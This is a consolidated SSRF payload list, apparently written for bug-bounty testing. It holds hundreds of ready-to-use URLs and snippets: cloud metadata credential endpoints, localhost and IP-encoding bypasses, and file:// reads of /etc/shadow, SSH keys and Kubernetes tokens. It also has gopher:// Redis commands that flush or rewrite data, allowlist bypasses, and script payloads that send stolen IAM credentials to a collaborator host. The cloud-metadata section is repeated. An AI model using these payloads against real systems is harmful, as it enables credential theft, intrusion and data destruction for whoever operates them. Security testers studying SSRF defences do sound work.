### 2. 云元数据 — AWS / GCP / Azure / 其他（约 80 个）

#### AWS（IMDSv1）

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
http://169.254.169.254/latest/meta-data/iam/info
http://169.254.169.254/latest/meta-data/instance-id
http://169.254.169.254/latest/meta-data/instance-type
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/local-ipv4
http://169.254.169.254/latest/meta-data/public-ipv4
http://169.254.169.254/latest/meta-data/public-hostname
http://169.254.169.254/latest/meta-data/mac
http://169.254.169.254/latest/meta-data/network/
http://169.254.169.254/latest/meta-data/placement/
http://169.254.169.254/latest/meta-data/placement/availability-zone
http://169.254.169.254/latest/meta-data/placement/region
http://169.254.169.254/latest/meta-data/profile
http://169.254.169.254/latest/meta-data/reservation-id
http://169.254.169.254/latest/meta-data/security-groups
http://169.254.169.254/latest/meta-data/services/
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/dynamic/instance-identity/pkcs7
http://169.254.169.254/latest/dynamic/instance-identity/signature
http://169.254.169.254/latest/api/token
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/
```

#### GCP

```text
http://metadata.google.internal/
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
http://metadata.google.internal/computeMetadata/v1/instance/zone
http://metadata.google.internal/computeMetadata/v1/instance/hostname
http://169.254.169.254/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
http://169.254.169.254/computeMetadata/v1/project/project-id
http://metadata/
```

#### Azure

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/instance?api-version=2020-09-01
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2019-08-01&resource=https://vault.azure.net/
http://169.254.169.254/metadata/scheduledevents?api-version=2020-07-01
```

#### DigitalOcean / Alibaba / Oracle / 其他

```text
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/hostname
http://169.254.169.254/metadata/v1/region
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://192.0.0.192/latest/
http://192.0.0.192/latest/meta-data/
http://192.0.0.192/opc/v1/instance/
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/
http://metadata/
```

---
Brief note: use only against systems you are **explicitly authorized** to test. Below is the consolidated, deduplicated list (previous ~500 + bug bounty additions), payload-only format.

---

### 1. Localhost & IP Bypass

```text
http://127.0.0.1
http://127.0.0.1:80
http://127.0.0.1:443
http://127.0.0.1:8080
http://127.0.0.1:8000
http://127.0.0.1:3000
http://127.0.0.1:5000
http://127.0.0.1:8888
http://127.0.0.1:9000
http://127.0.0.1:9090
http://127.0.0.1:10000
http://127.0.0.1:22
http://127.0.0.1:25
http://127.0.0.1:110
http://127.0.0.1:143
http://127.0.0.1:445
http://127.0.0.1:993
http://127.0.0.1:995
http://127.0.0.1:2049
http://127.0.0.1:2181
http://127.0.0.1:2379
http://127.0.0.1:2379/health
http://127.0.0.1:3001
http://127.0.0.1:3306
http://127.0.0.1:5432
http://127.0.0.1:5601
http://127.0.0.1:5601/api/status
http://127.0.0.1:5672
http://127.0.0.1:5984
http://127.0.0.1:5984/_all_dbs
http://127.0.0.1:6379
http://127.0.0.1:6379/info
http://127.0.0.1:6443
http://127.0.0.1:6443/healthz
http://127.0.0.1:7001
http://127.0.0.1:7001/console
http://127.0.0.1:8000/docs
http://127.0.0.1:8000/openapi.json
http://127.0.0.1:8080/actuator
http://127.0.0.1:8080/actuator/env
http://127.0.0.1:8080/actuator/health
http://127.0.0.1:8080/manager/html
http://127.0.0.1:8080/jenkins
http://127.0.0.1:8081
http://127.0.0.1:8086
http://127.0.0.1:8086/health
http://127.0.0.1:8088
http://127.0.0.1:8181
http://127.0.0.1:8200
http://127.0.0.1:8200/v1/sys/health
http://127.0.0.1:8282
http://127.0.0.1:8443
http://127.0.0.1:8443/manager/html
http://127.0.0.1:8500
http://127.0.0.1:8500/v1/agent/self
http://127.0.0.1:8600
http://127.0.0.1:8761
http://127.0.0.1:8848
http://127.0.0.1:9001
http://127.0.0.1:9042
http://127.0.0.1:9092
http://127.0.0.1:9200
http://127.0.0.1:9200/_cat/indices
http://127.0.0.1:9300
http://127.0.0.1:9990
http://127.0.0.1:11211
http://127.0.0.1:11211/stat
http://127.0.0.1:15672
http://127.0.0.1:15672/api/overview
http://127.0.0.1:2375
http://127.0.0.1:2375/version
http://127.0.0.1:2375/containers/json
http://127.0.0.1:27017
http://127.0.0.1:50000
http://127.0.0.1:50070
http://127.0.0.1:61616
http://localhost
http://localhost:80
http://localhost:443
http://localhost:8080
http://localhost.
http://localhost.localdomain
http://localhost.localdomain:80
http://localtest.me
http://localtest.me/admin
http://0
http://0:80
http://0:443
http://0.0.0.0
http://0.0.0.0:80
http://[::]
http://[::1]
http://[::1]:80
http://[::1]:8080
http://[0:0:0:0:0:0:0:1]
http://[0000::1]
http://[::ffff:127.0.0.1]
http://[::ffff:127.0.0.1]:80
http://[::ffff:127.0.0.1]:8080
http://[::ffff:7f00:1]
http://[::ffff:0x7f000001]
http://[0:0:0:0:0:ffff:127.0.0.1]
http://[::1%25]
http://2130706433
http://2130706433:80
http://0x7f000001
http://0x7f000001:80
http://0x7f.0x0.0x0.0x1
http://0177.0.0.1
http://0177.0.0.1:80
http://017700000001
http://127.000.000.001
http://127.1
http://127.1:80
http://127.1:443
http://127.0.1
http://127.0.1:80
http://127.0.1:8080
http://①②⑦.0.0.1
http://①②⑦.⓪.⓪.①
http://127。0。0。1/
http://127.0.0.1.
http://127.0.0.1.nip.io
http://127.0.0.1.nip.io/admin
http://127.0.0.1.sslip.io
```

---

### 2. Cloud Metadata

```text
http://169.254.169.254/
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/
http://169.254.169.254/latest/meta-data/iam/info
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
http://169.254.169.254/latest/meta-data/instance-id
http://169.254.169.254/latest/meta-data/instance-type
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/local-ipv4
http://169.254.169.254/latest/meta-data/public-ipv4
http://169.254.169.254/latest/meta-data/public-hostname
http://169.254.169.254/latest/meta-data/mac
http://169.254.169.254/latest/meta-data/network/
http://169.254.169.254/latest/meta-data/placement/
http://169.254.169.254/latest/meta-data/placement/availability-zone
http://169.254.169.254/latest/meta-data/placement/region
http://169.254.169.254/latest/meta-data/profile
http://169.254.169.254/latest/meta-data/reservation-id
http://169.254.169.254/latest/meta-data/security-groups
http://169.254.169.254/latest/meta-data/services/
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/dynamic/instance-identity/pkcs7
http://169.254.169.254/latest/dynamic/instance-identity/signature
http://169.254.169.254/latest/api/token
http://169.254.169.254.nip.io/latest/meta-data/
http://169.254.169.254.nip.io/latest/meta-data/iam/security-credentials/
http://169.254.169.254.nip.io/latest/user-data
http://metadata.google.internal/
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
http://metadata.google.internal/computeMetadata/v1/instance/zone
http://metadata.google.internal/computeMetadata/v1/instance/hostname
http://169.254.169.254/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
http://169.254.169.254/computeMetadata/v1/project/project-id
http://metadata/
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/instance?api-version=2020-09-01
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2019-08-01&resource=https://vault.azure.net/
http://169.254.169.254/metadata/scheduledevents?api-version=2020-07-01
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/hostname
http://169.254.169.254/metadata/v1/region
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://192.0.0.192/latest/
http://192.0.0.192/latest/meta-data/
http://192.0.0.192/opc/v1/instance/
```

---

### 3. IPv6 Transition / NAT64 / sslip.io (Bug Bounty Sourced)

```text
http://fd00-ec2--254.sslip.io/latest/meta-data/
http://fd00-ec2--254.sslip.io/latest/meta-data/iam/security-credentials/
http://fd20-ce--254.sslip.io/latest/meta-data/
http://0-0-0-0-0-0-0-1.sslip.io/
http://0-0-0-0-0-0-ffff-a9fe-a9fe.sslip.io/
http://[64:ff9b:1::7f00:1]/
http://[64:ff9b::a9fe:a9fe]/
http://[::ffff:169.254.169.254]/
http://[::ffff:a9fe:a9fe]/
http://[::ffff:127.0.0.1]/
http://[2002:7f00:1::]/
http://[2002:a9fe:a9fe::]/
```

---

### 4. File Wrappers & Local File Read

```text
file:///etc/passwd
file:///etc/shadow
file:///etc/hostname
file:///etc/hosts
file:///etc/issue
file:///etc/group
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/self/cwd/config.yml
file:///proc/self/cwd/.env
file:///proc/version
file:///root/.aws/credentials
file:///root/.ssh/id_rsa
file:///root/.ssh/authorized_keys
file:///root/.docker/config.json
file:///var/log/syslog
file:///var/log/auth.log
file:///var/log/apache2/access.log
file:///var/log/nginx/access.log
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
file:///var/run/secrets/kubernetes.io/serviceaccount/namespace
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=/etc/passwd
php://filter/convert.base64-encode/resource=config.php
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==
expect://id
phar://upload/evil.phar.jpg
```

---

### 5. Protocol Diversity — Gopher / Dict / LDAP / Other

```text
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aFLUSHALL%0d%0a
gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$1%0d%0a1%0d%0a$30%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0d%0a
gopher://127.0.0.1:6379/_CONFIG%20GET%20dir%0d%0a
gopher://127.0.0.1:6379/_INFO%0d%0a
gopher://127.0.0.1:6379/_KEYS%20*%0d%0a
gopher://127.0.0.1:11211/_stats%0d%0a
gopher://127.0.0.1:11211/_set%20a%200%200%201%0d%0a1%0d%0a
gopher://127.0.0.1:25/_HELO%20a%0aMAIL%20FROM:test@test.com%0aRCPT%20TO:test@test.com%0aDATA%0aSubject:%20test%0a%0atest%0a.%0a
gopher://127.0.0.1:3306/_
gopher://127.0.0.1:5432/_
gopher://127.0.0.1:9000/_
dict://127.0.0.1:6379/info
dict://127.0.0.1:6379/keys%20*
dict://127.0.0.1:11211/stats
dict://127.0.0.1:11211/stat
dict://127.0.0.1:11211/version
ldap://127.0.0.1/
ldap://127.0.0.1:389/
ldap://127.0.0.1:636/
ldaps://127.0.0.1/
ftp://127.0.0.1/
ftp://127.0.0.1:21/
sftp://127.0.0.1/
tftp://127.0.0.1/
nfs://127.0.0.1/export
imap://127.0.0.1:143
pop3://127.0.0.1:110
mqtt://127.0.0.1:1883
ws://127.0.0.1:8080/
wss://127.0.0.1:8443/
ssh://127.0.0.1:22
telnet://127.0.0.1:23
smb://127.0.0.1/
smb://127.0.0.1:445/
netbios://127.0.0.1/
ajp://127.0.0.1:8009/
fastcgi://127.0.0.1:9000/
memcached://127.0.0.1:11211/
redis://127.0.0.1:6379/
mysql://127.0.0.1:3306/
postgres://127.0.0.1:5432/
mongodb://127.0.0.1:27017/
amqp://127.0.0.1:5672/
rabbitmq://127.0.0.1:5672/
docker://127.0.0.1:2375/
```

---

### 6. URL Parser / Allowlist Bypass

```text
http://TARGET@127.0.0.1/
http://TARGET:80@127.0.0.1/
http://TARGET:443@127.0.0.1/
http://TARGET\@127.0.0.1/
http://TARGET%23@127.0.0.1/
http://TARGET%2F@127.0.0.1/
http://127.0.0.1.TARGET/
http://127.0.0.1#@TARGET/
http://TARGET#@127.0.0.1/
http://TARGET:80#@127.0.0.1/
http://TARGET:80\@127.0.0.1/
http://TARGET%2e/
http://TARGET./
http://TARGET..
http://TARGET%00.127.0.0.1/
http://TARGET%0d%0a@127.0.0.1/
http://allowed.com#@127.0.0.1/
http://allowed.com:80@127.0.0.1/
http://127.0.0.1.allowed.com/
http://allowed.com.evil.com/
http://allowed.com@evil.com/
http://allowed.com\@evil.com/
http://allowed.com%23@evil.com/
http://allowed.com%2F@evil.com/
http://allowed.com%2e/
http://allowed.com./
http://allowed.com:80@evil.com/
http://allowed.com:443@evil.com/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
http://127.1.1.1:80\@127.2.2.2:80/
http://1.1.1.1&@2.2.2.2#@3.3.3.3/
https://TARGET#expected-domain
https://attacker.com#expected-domain
http://attacker.com?.expected-domain
http://attacker.com#expected-domain
http://attacker.com\@expected-domain
http://attacker.com%23expected-domain
http://attacker.com%2Fexpected-domain
http://expected-domain.attacker.com
http://attacker.com/expected-domain
http://attacker.com/..;/expected-domain
http://attacker.com/%2e%2e/expected-domain
http://attacker.com/%2f..%2fexpected-domain
http://attacker.com//expected-domain
http://attacker.com/.expected-domain
http://attacker.com/;expected-domain
http://attacker.com/expected-domain?
http://attacker.com/expected-domain#
http://attacker.com/expected-domain@
http://expected.com@169.254.169.254/
http://169.254.169.254#expected.com
http://169.254.169.254\@expected.com
http://127.0.0.1%23@attacker.com/
http://127.0.0.1%00
http://attacker.com#@127.0.0.1/
http://127.0.0.1.attacker.com/
http://attacker.com\@127.0.0.1/
```

---

### 7. Double Encoding & Obfuscation

```text
http://127.0.0.1/%2561dmin
http://127.0.0.1/%252e%252e/
http://127.0.0.1/%2e%2e/
http://127.0.0.1/%2f/
http://127.0.0.1%2f
http://127.0.0.1%00
http://127.0.0.1%0d%0a
http://127.0.0.1%23
http://127.0.0.1%3f
http://127.0.0.1%40
http://127.0.0.1%252f
http://127.0.0.1%252e
http://127.0.0.1%2523
http://127.0.0.1%253f
http://127.0.0.1%2540
http://%31%32%37%2e%30%2e%30%2e%31/
http://%31%32%37%2e%31/
http://%6c%6f%63%61%6c%68%6f%73%74/
http://%6c%6f%63%61%6c%68%6f%73%74%2e/
http://127.0.0.1:80%2f
http://127.0.0.1:80%252f
http://127.0.0.1:80%00
http://127.0.0.1:80%0d%0a
http://127.0.0.1:80%23
http://127.0.0.1:80%3f
http://127.0.0.1:80%40
http://127.0.0.1:80%2523
http://127.0.0.1:80%253f
http://127.0.0.1:80%2540
```

---

### 8. DNS Rebinding / OAST / 1u.ms

```text
http://COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN:80/
http://COLLABORATOR_DOMAIN:443/
http://COLLABORATOR_DOMAIN:PORT/
http://sub.COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN/127.0.0.1
http://COLLABORATOR_DOMAIN#127.0.0.1
http://COLLABORATOR_DOMAIN?.127.0.0.1
http://COLLABORATOR_DOMAIN@127.0.0.1
http://127.0.0.1.COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN.TARGET/
http://$DATA_BASE32.COLLABORATOR_DOMAIN/
http://`id`.COLLABORATOR_DOMAIN/
http://`whoami`-test.COLLABORATOR_DOMAIN/
http://rebind.COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN/ssrf
http://COLLABORATOR_DOMAIN/ssrf?url=http://127.0.0.1/
http://make-1.2.3.4-rebind-127.0.0.1-rr.1u.ms/
http://make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms/
http://make-127-0-0-1-rr-COLLABORATOR_DOMAIN.1u.ms/
http://make-169-254-169-254-rr-COLLABORATOR_DOMAIN.1u.ms/
http://spoofed.burpcollaborator.net/
```

---

### 9. Open Redirect Chains & Common Parameters

```text
http://TARGET/redirect?url=http://127.0.0.1/
http://TARGET/redirect?url=http://169.254.169.254/latest/meta-data/
http://TARGET/fetch?url=http://127.0.0.1:6379/
http://TARGET/proxy?url=http://127.0.0.1:8080/
http://TARGET/api?url=http://127.0.0.1/
http://TARGET/img?url=http://127.0.0.1/
http://TARGET/webhook?url=http://127.0.0.1/
http://TARGET/callback?url=http://127.0.0.1/
http://TARGET/feed?url=http://127.0.0.1/
http://TARGET/import?url=http://127.0.0.1/
http://TARGET/preview?url=http://127.0.0.1/
http://TARGET/thumbnail?url=http://127.0.0.1/
http://TARGET/pdf?url=http://127.0.0.1/
http://TARGET/url=http://127.0.0.1/
http://TARGET/?url=http://127.0.0.1/
http://TARGET/?redirect=http://127.0.0.1/
http://TARGET/?target=http://127.0.0.1/
http://TARGET/?dest=http://127.0.0.1/
http://TARGET/?next=http://127.0.0.1/
http://TARGET/?proxy=http://127.0.0.1/
http://TARGET/fetch?url=http://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/
http://TARGET/fetch?url=http://httpbin.org/redirect-to?url=http://127.0.0.1:6379/
http://TARGET/fetch?url=http://httpbin.org/redirect-to?url=http://localhost/admin
http://TARGET/fetch?url=http://httpbin.org/redirect-to?url=http://metadata.google.internal/computeMetadata/v1/
http://TARGET/fetch?url=http://COLLABORATOR_DOMAIN/redirect?target=http://169.254.169.254/latest/meta-data/
http://TARGET/fetch?url=http://COLLABORATOR_DOMAIN/redirect?target=http://127.0.0.1:8080/
```

---

### 10. Kubernetes / Internal Service Names

```text
http://kubernetes:443
http://kubernetes.default.svc
http://kubernetes.default.svc:443
http://kubernetes.default.svc/api
http://internal-admin.corp
http://intranet
http://proxy
http://mail
http://exchange
http://ad
http://fw
http://reverse-proxy
http://internal.example.test
http://admin.example.test
http://staging.example.test
http://internal.service
```

---

### 11. PDF / Headless Browser / FFmpeg SSRF

```html
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<iframe src="http://127.0.0.1:6379/"></iframe>
<iframe src="http://metadata.google.internal/computeMetadata/v1/"></iframe>
<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/></svg>
<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="http://127.0.0.1:8080/actuator/env"/></svg>
<script>fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(d=>fetch('http://COLLABORATOR_DOMAIN/?'+btoa(d)))</script>
<script>fetch('http://127.0.0.1:6379/info').then(r=>r.text()).then(d=>fetch('http://COLLABORATOR_DOMAIN/?'+btoa(d)))</script>
<object data="http://169.254.169.254/latest/meta-data/"></object>
<embed src="http://169.254.169.254/latest/meta-data/">
<meta http-equiv="refresh" content="0;url=http://169.254.169.254/latest/meta-data/">
```

---

### 12. Blind SSRF Signals — OAST & Timing

```text
http://COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN:80/
http://COLLABORATOR_DOMAIN:443/
http://sub.COLLABORATOR_DOMAIN/
http://COLLABORATOR_DOMAIN/ssrf?url=http://127.0.0.1/
http://127.0.0.1:22/
http://127.0.0.1:6379/
http://127.0.0.1:9200/_cat/indices
http://10.255.255.1/
http://192.0.2.1/
http://198.51.100.1/
http://203.0.113.1/
```

---

### 13. Host Header Triggered SSRF

```http
GET / HTTP/1.1
Host: internal.service
X-Forwarded-Host: 169.254.169.254
X-Forwarded-For: 127.0.0.1
```

```http
GET / HTTP/1.1
Host: 169.254.169.254
X-Forwarded-Host: 127.0.0.1
Referer: http://169.254.169.254/latest/meta-data/
```

```text
X-Forwarded-Host: 169.254.169.254
X-Forwarded-Server: 169.254.169.254
X-Forwarded-For: 127.0.0.1
Forwarded: host=169.254.169.254
X-Host: 169.254.169.254
X-HTTP-Host-Override: 169.254.169.254
Referer: http://169.254.169.254/latest/meta-data/
```

---

**Bug bounty usage priority**: DNS rebinding (`nip.io` / `sslip.io` / `1u.ms`) → open redirect chain (`httpbin.org/redirect-to`) → protocol smuggling (`gopher://` to Redis/Memcached) → IPv6 NAT64 (`fd00-ec2--254.sslip.io`). Use a **unique Collaborator subdomain per request** for blind SSRF attribution.
